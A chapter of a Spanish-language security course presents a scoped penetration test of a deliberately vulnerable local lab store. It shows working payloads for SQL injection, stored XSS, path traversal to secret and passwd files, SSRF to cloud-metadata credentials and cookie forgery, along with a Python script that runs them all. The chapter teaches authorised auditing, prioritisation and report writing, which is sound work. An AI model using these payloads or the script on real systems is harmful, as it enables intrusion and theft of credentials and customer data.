---
titulo: "Proyecto final: auditar y blindar la tienda"
curso: "Seguridad informática"
posicion: "Capítulo 14 de 14"
url: https://aaramirez.github.io/seguridad-informatica/14-proyecto-auditar-la-tienda.html
autor: "Alexander A. Ramírez M."
licencia: "CC BY-SA 4.0 (https://creativecommons.org/licenses/by-sa/4.0/deed.es)"
---

# Proyecto final: auditar y blindar la tienda

*Tienda Ejemplo encargó una auditoría de seguridad y el equipo te entregó una copia de su tienda que corre solo en tu computador. Tienes ocho fallas, de las que el curso explotó una por una en los capítulos anteriores, y una pregunta que ningún capítulo respondió: ¿cuál de las ocho importa más? La respuesta sorprende: no es la inyección SQL, la más famosa, sino una cookie que cualquiera construye en un segundo. Este capítulo reúne todo en una auditoría completa: acordar el alcance por escrito, reconocer la tienda, encadenar las fallas como lo haría el atacante, ponerles puntaje y prioridad, escribir el informe que un equipo pueda usar y comprobar, con los mismos exploits, que cada corrección cerró lo que decía cerrar.*

> Versión en Markdown de la página, para leerla con un asistente de IA. Los laboratorios y diagramas interactivos están en https://aaramirez.github.io/seguridad-informatica/14-proyecto-auditar-la-tienda.html.

El material de Computación está en proceso de curado: puede tener errores.

## Alcance y reglas de compromiso por escrito, aunque la tienda sea tuya

Una prueba de penetración (*penetration test*, o *pentest*) es un ataque autorizado, acotado y documentado. Las tres palabras importan igual: sin autorización es un delito (el [capítulo 1](https://aaramirez.github.io/seguridad-informatica/01-que-es-la-seguridad.html) explicó las leyes y por qué «era solo una prueba» no es defensa), sin alcance se vuelve un recorrido sin límite y sin documentación el equipo no puede arreglar nada. Por eso lo primero que se escribe no es un exploit sino un papel: el **alcance** (*scope*) y las **reglas de compromiso** (*rules of engagement*).

> **Imagínalo así.** Es el contrato con el cerrajero que viene a probar si tu casa es fácil de abrir. Dice cuál casa, cuáles puertas, en qué horas, si puede romper una ventana o solo mostrar que podría, a quién llamar si pasa algo raro y qué te entregará al final. Sin ese papel, un cerrajero que abre tu puerta a las tres de la mañana es un ladrón, aunque tenga buenas intenciones.

Aquí la tienda es tuya, y el papel igual se escribe: es el hábito que se lleva a la vida real, y es la parte que protege al auditor. El de la tienda del curso cabe en una página:

```
# Alcance y reglas de compromiso: auditoría de la copia de laboratorio de Tienda Ejemplo

Autoriza: el equipo de la tienda, dueño del sistema.   Audita: el auditor (tú).

## En alcance
- La tienda en http://127.0.0.1:8080, en modo vulnerable (para encontrar) y en modo --segura
  (para volver a probar).
- El servicio interno de metadatos en http://127.0.0.1:8081, solo como destino de la falla SSRF
  (*server-side request forgery*: el servidor hace una petición hacia donde el atacante le indica; lo que la tienda alcanza, no como objetivo propio).
- Todos los datos son falsos: usuarios, pedidos, claves y credenciales de ejemplo.

## Fuera de alcance
- Cualquier otro computador, red, servicio o dato. Nada de escanear redes ajenas.
- Denegación de servicio, borrado de datos y cualquier prueba que deje la tienda inservible.

## Reglas
- Se prueba solo desde el computador del auditor, con las herramientas del curso.
- Si aparece un dato que parece real, se detiene la prueba y se avisa al equipo.
- Cada hallazgo se documenta con evidencia que el equipo pueda reproducir.
- Criterio de parada: las ocho fallas documentadas y la reprueba hecha. No se sigue «a ver qué más».

## Entregables
- Un informe con resumen ejecutivo, hallazgos priorizados y un anexo con la evidencia.
- Un informe de reprueba cuando el equipo corrija.
```

Dos líneas valen oro. «Si aparece un dato que parece real, se detiene» es la que convierte un accidente en un aviso en lugar de un incidente. Y el **criterio de parada** evita el error más común de quien aprende: seguir hasta que algo se rompa. Las metodologías conocidas piden lo mismo con otros nombres: la guía técnica de pruebas de seguridad del NIST (*National Institute of Standards and Technology*, el instituto de estándares de EE. UU.; [SP 800-115](https://csrc.nist.gov/pubs/sp/800/115/final)) y la guía de pruebas de seguridad web de OWASP (*Open Worldwide Application Security Project*, una fundación que publica guías abiertas de seguridad de aplicaciones; su guía se abrevia [WSTG](https://owasp.org/www-project-web-security-testing-guide/), *Web Security Testing Guide*) empiezan por la planificación y el acuerdo, antes de tocar el sistema.

*Diagrama: **El ciclo de una auditoría.** Siete estaciones en fila, con una flecha de vuelta del final al principio. ① Alcance y reglas por escrito. ② Reconocimiento y modelo de amenazas. ③ Explotar y encadenar. ④ Priorizar con CVSS (*Common Vulnerability Scoring System*, el sistema de puntaje de vulnerabilidades) y con el negocio. ⑤ Informe. ⑥ Corrección, a cargo del equipo. ⑦ Reprueba y cierre. Encima de las estaciones ③ y ⑦, el mismo conjunto de exploits: se usa para encontrar y, después, para comprobar. Una flecha curva une la reprueba con el reconocimiento: lo que se corrige cambia la superficie y puede abrir otra falla.* ([ver el diagrama](https://aaramirez.github.io/seguridad-informatica/14-proyecto-auditar-la-tienda.html#14-diagrama-1))

## Reconocimiento y modelo de amenazas actualizado

El **reconocimiento** (*reconnaissance*) responde a la pregunta del [capítulo 2](https://aaramirez.github.io/seguridad-informatica/02-modelo-de-amenazas.html): ¿qué superficie tiene esto? Con la tienda levantada (`python tienda_lab.py`), lo primero que se mira es lo que la tienda dice de sí misma. Una petición `curl -i http://127.0.0.1:8080/` devuelve la cabecera `Server: TiendaLab/1.0`: el servidor se presenta con nombre y versión, sin que nadie se lo pida. Otras rutas que el atacante prueba a ciegas (`/.env`, `/admin.php`, `/backup.zip`, `/robots.txt`) devuelven 404, y cada una queda en `registro-tienda.log`; quien audita deja la misma huella que dejaría el atacante, y eso es parte de la lección. Entrar como Renata revela la segunda pista: `Set-Cookie: sesion=MTA0Mg==; Path=/`, una cookie sin `HttpOnly` cuyo valor, al decodificarse en base64, es `1042`, el id de Renata.

Con el recorrido por la tienda se arma el inventario de la superficie, una fila por ruta con lo que recibe del cliente:

| Ruta | Método | Qué recibe | Frontera que cruza |
|---|---|---|---|
| `/buscar` | GET | `q` | navegador → servidor → base |
| `/producto/<sku>` y `/producto/<sku>/resenas` | GET, POST | texto de la reseña | navegador → servidor → base → otros navegadores |
| `/login` | POST | usuario y clave | navegador → servidor |
| `/cuenta` y `/cuenta/direccion` | GET | `nueva` | navegador → servidor → base |
| `/api/pedidos/<id>` | GET | `id` en la ruta | navegador → servidor → base |
| `/importar-imagen` | POST | `url` | servidor → servicio interno |
| `/descargas` | GET | `archivo` | servidor → sistema de archivos |
| `/admin`, `/admin/exportar` | GET | `tabla` | navegador (con rol) → servidor |

*Diagrama: **El modelo de amenazas de la tienda, con las ocho fallas.** De izquierda a derecha: el navegador del cliente, el servidor de la tienda en el centro, y a la derecha la base de datos, el servicio interno de metadatos y el sistema de archivos (con `config/secretos.env`). Dos fronteras de confianza punteadas: una entre el navegador y el servidor, otra entre el servidor y lo interno. Sobre cada flecha, la falla que la explota: F1 (inyección en `/buscar`), F2 (XSS, *cross-site scripting*: un guion ajeno que se ejecuta en el navegador de otra persona, en las reseñas), F3 (CSRF, *cross-site request forgery*: una página ajena hace que tu navegador envíe una orden que tú no diste), F4 (SSRF hacia los metadatos), F5 (recorrido de rutas hacia los secretos), F6 (pedido ajeno), F7 (hashes en MD5 dentro de la base) y F8 (la cookie que se construye a mano, en la frontera del navegador).* ([ver el diagrama](https://aaramirez.github.io/seguridad-informatica/14-proyecto-auditar-la-tienda.html#14-diagrama-2))

Con el inventario se actualiza el modelo de amenazas con el método STRIDE (*Spoofing, Tampering, Repudiation, Information disclosure, Denial of service, Elevation of privilege*: suplantación, alteración, repudio, divulgación, denegación de servicio y elevación de privilegios). Esta vez las preguntas son concretas: ¿quién puede **suplantar** a otro usuario? (la cookie de F8); ¿qué se puede **alterar** sin permiso? (la dirección, por F3); ¿qué se **divulga**? (hashes, pedidos ajenos, secretos, credenciales de la nube); ¿qué acciones podría **negar** el atacante porque no se registraron? (casi todas: el registro solo anota la petición, no los eventos de seguridad); ¿qué se puede **denegar**? (ninguna prueba de este tipo está en alcance) y ¿dónde se **eleva** un privilegio? (de cliente a administrador, por cuatro caminos: la cookie construida a mano de F8; la cadena F1 + F7, que entrega el hash de `admin` y su clave; el robo de la cookie de otra persona con F2; y la fuerza bruta de `admin123` contra un inicio de sesión sin bloqueo, otra vez F8). Cada fila apunta a un lugar del inventario que se prueba en la sección siguiente.

## Explotar: encadenar fallas pequeñas hasta un impacto grande

Se explota cada falla con la prueba mínima que demuestra que existe, y siempre con la **evidencia** a mano (la petición y la respuesta). Reproducidas contra la tienda en modo vulnerable en este computador, las ocho dan lo que sigue:

| Falla | Petición | Resultado observado |
|---|---|---|
| F1 | `GET /buscar?q='` y después `q=' UNION SELECT usuario, hash, 0 FROM usuarios --` | 500 con el mensaje `unrecognized token: "'"` de SQLite; después 200 con los 12 pares usuario-hash |
| F2 | reseña con `<script>…</script>` en `SKU-00088`, y abrir el producto | el `<script>` llega crudo a la página; la cookie sin `HttpOnly` es legible por ese script |
| F3 | `GET /cuenta/direccion?nueva=Calle+del+atacante+1` con la cookie de Renata | 303 y su dirección cambió |
| F4 | `POST /importar-imagen` con la cookie de Renata y `url=http://127.0.0.1:8081/latest/meta-data/iam/security-credentials/tienda-rol` | 200 con `AKIAEJEMPLO0000FALSO` |
| F5 | `GET /descargas?archivo=../config/secretos.env` y `../../../etc/passwd` | 200 con `PASARELA_CLAVE=pe_test_0000ejemplo0000falso0000` y con un `passwd` falso |
| F6 | `GET /api/pedidos/59530` como Renata | 200 con el pedido de Martina |
| F7 | el hash de `admin` que sacó F1 | `0192023a7bbd73250516f069df18b500`, que es `MD5("admin123")`: cae en segundos |
| F8 | `GET /admin` con `Cookie: sesion=MQ==`; ocho claves malas seguidas | 200 (administrador); ocho 401 sin ningún bloqueo |

Cada fila es una puerta; el atacante no las abre una por una sino que **encadena**. Esto es lo que enseña una auditoría que un escáner no da: que fallas de severidad media, juntas, valen más que cada una. La cadena principal, la que el [capítulo 12](https://aaramirez.github.io/seguridad-informatica/12-deteccion-y-respuesta.html) vio en los registros la madrugada del sábado 12 de diciembre de 2026, es esta:

1. **F1**: `/buscar?q=' UNION SELECT usuario, hash, 0 FROM usuarios --` entrega los hashes de las 12 cuentas (en el registro, 02:24:41).
2. **F7**: los hashes son MD5 sin sal, así que `admin123` cae fuera de línea con un diccionario. Con las cuentas de la tienda, **diez de las doce** caen con diccionario y reglas ([capítulo 8](https://aaramirez.github.io/seguridad-informatica/08-autenticacion-y-sesiones.html)).
3. **Entrar como `admin`**: `POST /login` con la clave rota (02:31:02), y desde ahí `GET /admin` (02:31:40).
4. **Exfiltrar**: `GET /admin/exportar?tabla=pedidos` entrega todos los pedidos (02:33:15).

Y hay dos caminos laterales: **F4** lleva a las credenciales del rol `tienda-rol` en la nube (a las 02:35:20 del incidente) y **F5** lleva a `secretos.env` y su clave de la pasarela. Además, un **atajo**: con **F8**, el atacante se salta los pasos 1 a 3 y entra como administrador con la cookie `MQ==`, sin romper nada.

*Diagrama: **La cadena del atacante.** Un flujo de izquierda a derecha con cuatro cajas conectadas: F1 «el buscador entrega los 12 hashes», F7 «el MD5 sin sal cae fuera de línea», «entra como admin» y «exporta los pedidos». Debajo, una flecha larga y punteada que sale del inicio y llega a «entra como admin»: el atajo F8, la cookie `MQ==`. A un lado, dos ramas que salen de «el servidor confía en lo que le piden»: F4 hacia las credenciales de la nube y F5 hacia el archivo de secretos de la pasarela. Cada caja lleva su puntaje CVSS.* ([ver el diagrama](https://aaramirez.github.io/seguridad-informatica/14-proyecto-auditar-la-tienda.html#14-diagrama-3))

El primer laboratorio es exactamente este trabajo: la tienda con todas sus fallas activas, una consola para mandarle peticiones y un tablero que marca cada hallazgo con su severidad cuando lo consigues.

> **Laboratorio interactivo: La tienda con todas sus fallas activas: encuentra, encadena y documenta; el tablero marca cada hallazgo y su severidad**
>
> Empieza por la portada y recorre la tienda con la consola: manda peticiones y mira las respuestas. El tablero se llena con cada falla que explotas, con su puntaje CVSS 3.1 y la evidencia (la petición que la demostró). Si te atascas, pulsa «Pista». Tienes una herramienta fuera de línea para romper hashes con diccionario y reglas, y abajo se van armando las notas de evidencia para el informe. Fíjate en la cadena: cada eslabón se enciende cuando lo recorres, y mira cuál es el camino más corto al panel de administración.
>
> Misma tienda que `tienda_lab.py` en modo vulnerable: los mismos productos, usuarios, pedidos y respuestas. El atajo «Entrar como Renata» ya trae su usuario y su clave; las demás cuentas las consigues tú. Un hallazgo se marca cuando una petición logra lo que la falla permite (por ejemplo, leer el pedido de otra persona), no por escribir una ruta cualquiera. Nada de esto hace una petición de red: la «tienda» es un programa de esta página.
>
> Se usa en la página: https://aaramirez.github.io/seguridad-informatica/14-proyecto-auditar-la-tienda.html#14-lab-1

### Práctica (en la terminal): Reproduce los ocho hallazgos contra la tienda del curso, en modo vulnerable y en modo `--segura`

Vas a correr un script de auditoría de unas 90 líneas que repite los exploits del curso contra la tienda y dice, falla por falla, si siguen abiertos o quedaron cerrados. Es la reprueba hecha programa: la misma lista de pruebas antes y después de la corrección. Todo corre en tu computador, solo contra la tienda del curso. Necesitas Python 3.9 o más nuevo.

Si no hiciste la práctica del capítulo 13, crea la carpeta de trabajo y descarga la tienda:

```
# Windows (PowerShell)
New-Item -ItemType Directory -Force $HOME\seguridad
cd $HOME\seguridad
python -m venv .venv
.venv\Scripts\Activate.ps1
curl.exe -O https://aaramirez.github.io/seguridad-informatica/codigo/tienda_lab.py

# macOS y Linux
mkdir -p ~/seguridad
cd ~/seguridad
python3 -m venv .venv
source .venv/bin/activate
curl -O https://aaramirez.github.io/seguridad-informatica/codigo/tienda_lab.py
```

Guarda este programa como `auditoria.py` en `seguridad`. Usa solo la biblioteca estándar:

```
"""Reproduce los ocho hallazgos de la auditoría contra la tienda del curso (solo en 127.0.0.1).
Uso: python auditoria.py [host:puerto] [host:puerto-interno]"""
import base64
import hashlib
import http.client
import re
import sys
import urllib.parse

HOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1:8080"
INTERNO = sys.argv[2] if len(sys.argv) > 2 else "127.0.0.1:8081"

def pedir(metodo, ruta, galleta=None, datos=None):
    c = http.client.HTTPConnection(HOST, timeout=8)
    cab = {"Cookie": "sesion=" + galleta} if galleta else {}
    cuerpo = None
    if datos is not None:
        cuerpo = urllib.parse.urlencode(datos)
        cab["Content-Type"] = "application/x-www-form-urlencoded"
    c.request(metodo, ruta, body=cuerpo, headers=cab)
    r = c.getresponse()
    texto = r.read().decode("utf-8", "replace")
    resp = (r.status, texto, r.getheader("Set-Cookie") or "")
    c.close()
    return resp

def entrar(usuario, clave):
    sc = pedir("POST", "/login", datos={"usuario": usuario, "clave": clave})[2]
    m = re.search(r"sesion=([^;]+)", sc)
    return (m.group(1) if m else None), sc

H = {}  # hallazgo -> (abierto, evidencia)

def anota(falla, abierto, evidencia):
    H[falla] = abierto
    print(f"{falla}  {'ABIERTO' if abierto else 'cerrado':8}{evidencia}")

# F1: inyección SQL en el buscador
q = "' UNION SELECT usuario, hash, 0 FROM usuarios --"
st, t, _ = pedir("GET", "/buscar?q=" + urllib.parse.quote(q))
hashes = dict(re.findall(r"<td>([^<]+)</td><td>([0-9a-f]{32})</td>", t))
anota("F1", len(hashes) > 0, f"la inyección en el buscador devuelve {len(hashes)} hashes")
# F7: contraseñas en MD5 (se ve con lo que sacó F1)
if hashes:
    cae = [u for u, h in hashes.items() if h == hashlib.md5(b"admin123").hexdigest()]
    anota("F7", bool(cae), f"el hash de {cae[0]} es MD5('admin123')" if cae else "los hashes no son MD5 sin sal")
else:
    print("F7  n/d     sin hashes a la vista (F1 cerrada): revisa hash_clave() en el código")
# F2: XSS almacenado y cookie sin HttpOnly
ck, sc = entrar("renata.ortiz", "clave-de-ejemplo")
carga = "<script>alert(1)</script>"
pedir("POST", "/producto/SKU-00088/resenas", ck, {"texto": carga})
pagina = pedir("GET", "/producto/SKU-00088")[1]
anota("F2", carga in pagina, "la reseña con <script> llega " + ("cruda" if carga in pagina else "codificada") + "; cookie " + ("SIN" if "HttpOnly" not in sc else "con") + " HttpOnly")
# F3: CSRF
pedir("GET", "/cuenta/direccion?nueva=Calle+del+atacante+1", ck)
cuenta = pedir("GET", "/cuenta", ck)[1]
anota("F3", "Calle del atacante 1" in cuenta, "un GET con la cookie " + ("cambió" if "Calle del atacante 1" in cuenta else "no cambió") + " la dirección de envío")
# F4: SSRF
url = f"http://{INTERNO}/latest/meta-data/iam/security-credentials/tienda-rol"
st, t, _ = pedir("POST", "/importar-imagen", ck, {"url": url})
anota("F4", "AKIAEJEMPLO0000FALSO" in t, f"importar-imagen contestó {st}" + (" con las credenciales del rol" if "AKIA" in t else ""))
# F5: recorrido de rutas
st, t, _ = pedir("GET", "/descargas?archivo=" + urllib.parse.quote("../config/secretos.env"))
anota("F5", st == 200 and "PASARELA_CLAVE" in t, f"../config/secretos.env contestó {st}")
# F6: pedido ajeno
st, t, _ = pedir("GET", "/api/pedidos/59530", ck)
anota("F6", st == 200, f"Renata pide el 59530 de Martina: {st}")
# F8: cookie falsificada y sin límite de intentos
falsa = base64.b64encode(b"1").decode()
st_admin = pedir("GET", "/admin", falsa)[0]
codigos = [pedir("POST", "/login", datos={"usuario": "soporte", "clave": f"mala{i}"})[0] for i in range(8)]
anota("F8", st_admin == 200 or 429 not in codigos, f"cookie {falsa} en /admin: {st_admin}; 8 claves malas seguidas: {sorted(set(codigos))}")
# la cadena
if hashes.get("admin"):
    clave = "admin123" if hashes["admin"] == hashlib.md5(b"admin123").hexdigest() else None
    ca = entrar("admin", clave)[0] if clave else None
    st = pedir("GET", "/admin/exportar?tabla=pedidos", ca)[0] if ca else 0
    print(f"CADENA F1 → F7 → admin → exportar: {'abierta' if st == 200 else 'rota'}")
else:
    print("CADENA F1 → F7 → admin → exportar: rota en el primer eslabón (no salen hashes)")
st = pedir("GET", "/admin/exportar?tabla=pedidos", falsa)[0]
print(f"ATAJO F8 → exportar con la cookie {falsa}: {'abierto' if st == 200 else 'cerrado'}")
print(f"{sum(H.values())} hallazgos abiertos de {len(H)} comprobados")
```

En una terminal levanta la tienda; se queda corriendo. En otra, con el entorno activado, lanza la auditoría:

```
# Windows (PowerShell)
python tienda_lab.py
python auditoria.py

# macOS y Linux
python3 tienda_lab.py
python3 auditoria.py
```

(El primer comando va en la terminal de la tienda y el segundo, en la otra.) Detén la tienda con Ctrl+C y repite con `python tienda_lab.py --segura`; tarda unos segundos en arrancar, porque calcula doce hashes lentos. Mira también `registro-tienda.log`, que quedó escrito por tu propia auditoría. Reinicia la tienda (Ctrl+C y volver a levantarla) entre una prueba y otra: contra `--segura`, la auditoría deja bloqueada la cuenta `soporte` durante 15 minutos.

1. Cuenta cuántos hallazgos quedan abiertos en cada modo.
2. Busca en `registro-tienda.log` las líneas de tu auditoría: ¿se distinguen de las de un cliente normal? ¿Qué regla del capítulo 12 las habría detectado?
3. Cambia el programa para que tome los hashes con la inyección y pruebe una lista de diez contraseñas comunes contra cada uno: cuántas cuentas rompe.

**Qué observar:** en el modo vulnerable salen **8 de 8 hallazgos abiertos**, la cadena principal abierta y el atajo de la cookie falsificada también. En `--segura` salen **0 abiertos**; la F7 aparece como «n/d», porque con la F1 cerrada ya no hay hashes a la vista y el MD5 se comprueba leyendo `hash_clave()` en el código. Una tabla de «cerrado» no significa «sin riesgo»: significa que **estos** exploits ya no funcionan, y de lo que el script no prueba trata la última sección.

## Priorizar con CVSS y con el negocio

Con ocho hallazgos y tiempo limitado, el equipo necesita un orden. La base es el **CVSS 3.1**, el sistema de puntaje del [capítulo 1](https://aaramirez.github.io/seguridad-informatica/01-que-es-la-seguridad.html): un vector de métricas que se traduce en un puntaje de 0,0 a 10,0 y una severidad (Baja 0,1 a 3,9; Media 4,0 a 6,9; Alta 7,0 a 8,9; Crítica 9,0 a 10,0, los rangos de FIRST, el *Forum of Incident Response and Security Teams*, que mantiene el estándar). Las ocho fallas de la tienda, con el puntaje calculado con la fórmula de la especificación y su CWE (*Common Weakness Enumeration*, el catálogo público de tipos de debilidad):

| Falla | Qué | Vector CVSS 3.1 | Puntaje | Severidad | CWE |
|---|---|---|---|---|---|
| F8 | Sesión falsificable y sin límite de intentos | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` | 9,1 | Crítica | [CWE-330](https://cwe.mitre.org/data/definitions/330.html) y [CWE-307](https://cwe.mitre.org/data/definitions/307.html) |
| F4 | SSRF en `/importar-imagen` | `AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N` | 7,7 | Alta | [CWE-918](https://cwe.mitre.org/data/definitions/918.html) |
| F1 | Inyección SQL en `/buscar` | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` | 7,5 | Alta | [CWE-89](https://cwe.mitre.org/data/definitions/89.html) |
| F5 | Recorrido de rutas en `/descargas` | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` | 7,5 | Alta | [CWE-22](https://cwe.mitre.org/data/definitions/22.html) |
| F6 | Pedido ajeno (BOLA, *broken object level authorization*, autorización rota por objeto) | `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` | 6,5 | Media | [CWE-639](https://cwe.mitre.org/data/definitions/639.html) |
| F7 | Contraseñas en MD5 sin sal | `AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N` | 5,9 | Media | [CWE-916](https://cwe.mitre.org/data/definitions/916.html) |
| F2 | XSS almacenado | `AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N` | 5,4 | Media | [CWE-79](https://cwe.mitre.org/data/definitions/79.html) |
| F3 | CSRF al cambiar la dirección | `AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:L/A:N` | 4,3 | Media | [CWE-352](https://cwe.mitre.org/data/definitions/352.html) |

La lección salta a la vista: **la falla más grave, F8 con 9,1, no es la más famosa**. La inyección SQL es la que sale en los titulares y la que todos los cursos enseñan primero, pero la sesión que se construye a mano con `base64(id)` es peor porque no requiere conocimiento, ni herramientas, ni suerte: es un solo `curl` y se obtiene el administrador (confidencialidad e integridad altas, `C:H/I:H`). Es una falla de autenticación (el [capítulo 8](https://aaramirez.github.io/seguridad-informatica/08-autenticacion-y-sesiones.html)): la tienda confía en un dato que el cliente fabrica. El **diputado confundido** del [capítulo 10](https://aaramirez.github.io/seguridad-informatica/10-privilegios-y-aislamiento.html) es otra cosa: la F4, donde el servidor, que sí puede llegar a lo interno, es engañado para que pida lo que el atacante no alcanza.

*Diagrama: **Las ocho fallas por puntaje.** Barras horizontales ordenadas de mayor a menor, con su puntaje CVSS 3.1 al final y su color de severidad: F8 (9,1), F4 (7,7), F1 (7,5), F5 (7,5), F6 (6,5), F7 (5,9), F2 (5,4) y F3 (4,3). F1, F7 y F8 (la cadena principal y su atajo) llevan una marca. Una línea vertical marca los umbrales de severidad en 4,0, 7,0 y 9,0.* ([ver el diagrama](https://aaramirez.github.io/seguridad-informatica/14-proyecto-auditar-la-tienda.html#14-diagrama-4))

Pero el puntaje base es solo el punto de partida, y tiene tres límites que el auditor debe decir en voz alta. **No sabe nada del negocio**: un 6,5 que expone los datos de los clientes de una tienda puede importar más que un 7,5 que expone un servicio de pruebas (CVSS tiene métricas de entorno para eso, pero casi nadie las llena). **No ve las cadenas**: F1 (7,5) y F7 (5,9) valen poco por separado y mucho juntas, porque entre las dos entregan al administrador. Y **no dice cuánto cuesta arreglar**: F6 se cierra con una condición de una línea y F7 pide migrar todas las contraseñas. (La versión 4.0 de CVSS, de noviembre de 2023, afina algunas métricas con otros cálculos, pero el problema de fondo, que un puntaje no es un plan, sigue igual.) Por eso el orden de corrección combina cuatro cosas: el puntaje, si la falla participa de una cadena, qué datos del negocio expone y lo que cuesta cerrarla.

| Orden | Falla | Por qué en ese lugar | Costo de cerrarla |
|---|---|---|---|
| 1 | F8 | El puntaje más alto y el atajo más corto al administrador: nada del resto importa si la sesión se falsifica | Bajo: token al azar guardado en el servidor y bloqueo por intentos |
| 2 | F1 | Primer eslabón de la cadena y entrega los hashes de todos | Bajo: consulta parametrizada |
| 3 | F4 y F5 | Entregan credenciales de la nube y la clave de la pasarela: de ahí el daño sale de la tienda | Bajo: lista de destinos permitidos; en F5, nombres de archivo permitidos y, además, comprobar que la factura sea de un pedido de la sesión (la misma regla de F6) |
| 4 | F6 | Datos de clientes (nombres, totales, últimos 4 dígitos de la tarjeta); exige tener cuenta | Muy bajo: una comparación por pedido, más la prueba de abuso |
| 5 | F7 | Con F1 cerrada ya no hay hashes a la vista, pero el MD5 sigue ahí esperando la próxima fuga | Medio: migrar los hashes al siguiente inicio de sesión de cada usuario |
| 6 | F2 | Exige que alguien abra la reseña; la cookie con `HttpOnly` y la CSP (*Content Security Policy*, la cabecera que limita qué guiones carga la página) reducen el daño | Bajo |
| 7 | F3 | Cambia una dirección de envío y exige engañar a la víctima | Bajo |

## Escribir el informe: resumen ejecutivo, hallazgos, evidencia y recomendaciones

Una auditoría vale por su informe. Un hallazgo que el equipo no entiende o no puede reproducir se queda sin corregir, y entonces la auditoría no sirvió de nada. El informe tiene dos lectores con necesidades distintas: la persona que decide (qué tan grave es, qué hacer primero y cuánto cuesta) y la persona que corrige (qué petición lo demuestra y qué cambio lo cierra). Por eso se escribe en dos niveles.

**Resumen ejecutivo.** Una página, sin siglas que no se expliquen: el alcance, el resultado en una frase, lo más grave, el orden de corrección y el riesgo que queda. Para la tienda:

> Se auditó la copia de laboratorio de Tienda Ejemplo (127.0.0.1) con autorización escrita del equipo. Se encontraron **ocho fallas**, ninguna provocó daño y todas se reprodujeron con peticiones normales a la tienda. **La más grave es la sesión del cliente (9,1, crítica): cualquiera que conozca el número de un usuario puede fabricar su sesión, incluida la del administrador, sin conocer ninguna contraseña.** Dos de ellas encadenadas (la inyección en el buscador y las contraseñas débiles) le dan a un atacante la lista completa de pedidos en menos de diez minutos, y la sesión falsificada lo logra sola. Se recomienda corregir primero la sesión y el buscador, que cortan los dos caminos al administrador, y después las filtraciones hacia la nube y la pasarela. Con todas las correcciones aplicadas, los exploits de la auditoría dejaron de funcionar, pero quedan tres observaciones sin cerrar (ver el cierre).

**Hallazgos.** Cada uno con la misma plantilla, para que se lean igual y se comparen: identificador y título, severidad con su vector, **descripción**, **evidencia**, **impacto**, **corrección** y **verificación**:

```
## H-NN · Título corto que diga qué falla y dónde

Severidad: Crítica 9,1 · CVSS 3.1: AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N · CWE-NNN
Dónde: ruta, parámetro o componente.

### Descripción
Qué ocurre, en dos o tres frases, para alguien que no estuvo en la prueba.

### Evidencia
Los pasos exactos para reproducirlo: la petición, la respuesta y, si ayuda, la línea del registro.
Sin datos reales, sin credenciales válidas; con valores de ejemplo.

### Impacto
Qué logra un atacante y qué dato o función pierde el negocio. Si el hallazgo es un eslabón
de una cadena, di de cuál.

### Corrección
El cambio concreto (no «mejorar la seguridad») y qué defensa del curso aplica.

### Verificación
La misma prueba de la evidencia, ejecutada después de la corrección, y el resultado esperado.
```

Como ejemplo desarrollado, el hallazgo más grave de la tienda, **F8**, con la evidencia de la auditoría real:

```
## H-01 · La sesión se puede falsificar y el inicio de sesión no limita los intentos

Severidad: Crítica 9,1 · CVSS 3.1: AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N · CWE-330 y CWE-307
Dónde: POST /login y la cookie «sesion» (todas las rutas que identifican al usuario).

### Descripción
Al entrar, la tienda entrega una cookie cuyo valor es el id del usuario en base64: para Renata
(id 1042), sesion=MTA0Mg==. El servidor acepta cualquier cookie que decodifique a un id existente,
sin comprobar que la emitió él. Además, /login no limita los intentos fallidos.

### Evidencia
1. Entrar como Renata y leer la cabecera de la respuesta:
   POST /login  usuario=renata.ortiz&clave=clave-de-ejemplo
   Set-Cookie: sesion=MTA0Mg==; Path=/          (sin HttpOnly, sin Secure)
2. Decodificar el valor:  echo MTA0Mg== | base64 -d   ->   1042
3. Fabricar la cookie del administrador (id 1):  echo -n 1 | base64   ->   MQ==
4. Usarla sin haber entrado nunca:
   curl -s -o /dev/null -w "%{http_code}" --cookie "sesion=MQ==" http://127.0.0.1:8080/admin
   200
   GET /admin/exportar?tabla=pedidos con la misma cookie: 200 y los 3 pedidos en CSV.
5. Ocho claves incorrectas seguidas contra «soporte» en /login: ocho respuestas 401, ninguna 429.
Línea del registro (de la prueba en el laboratorio): 2026-12-14T10:12:07-05:00 127.0.0.1 GET /admin 200 usuario=admin

### Impacto
Cualquiera que sepa o adivine un id de usuario (los ids son números pequeños y consecutivos en
la práctica) toma su cuenta sin contraseña, el administrador incluido: lee y exporta todos los
pedidos y los datos de los clientes. No requiere herramientas ni conocimiento. Además, la falta
de límite deja el relleno de credenciales sin freno (el de la madrugada del incidente: 1.240 intentos).
Es el atajo de la cadena principal: salta F1 y F7.

### Corrección
- Emitir como sesión un token al azar de 256 bits (secrets.token_urlsafe(32)) y guardar en el
  servidor a qué usuario corresponde; una cookie que no esté en la tabla es «sin sesión».
- Cookie con HttpOnly y SameSite=Strict (y Secure cuando haya HTTPS, el protocolo web cifrado); caducidad.
- Bloquear 15 minutos tras 5 fallos y responder 429 con Retry-After.

### Verificación
Con tienda_lab.py --segura:
- La cookie de Renata es sesion=<token largo al azar>; HttpOnly; SameSite=Strict.
- GET /admin con sesion=MQ==  ->  403.
- El sexto intento fallido contra el mismo usuario  ->  429.
- Una sesión legítima de Renata sigue funcionando en /cuenta y en sus pedidos.
```

Fíjate en lo que tiene el ejemplo y a veces falta en un informe: **pasos numerados que cualquiera repite**, una **verificación que incluye que lo legítimo sigue funcionando** (una corrección que rompe el uso normal no es una corrección) y un impacto escrito para quien decide, con el dato concreto que se pierde. Reglas del oficio: nada de secretos reales en la evidencia (aquí todo es falso a propósito), la gravedad con su vector para que se pueda discutir, y una sola falla por hallazgo.

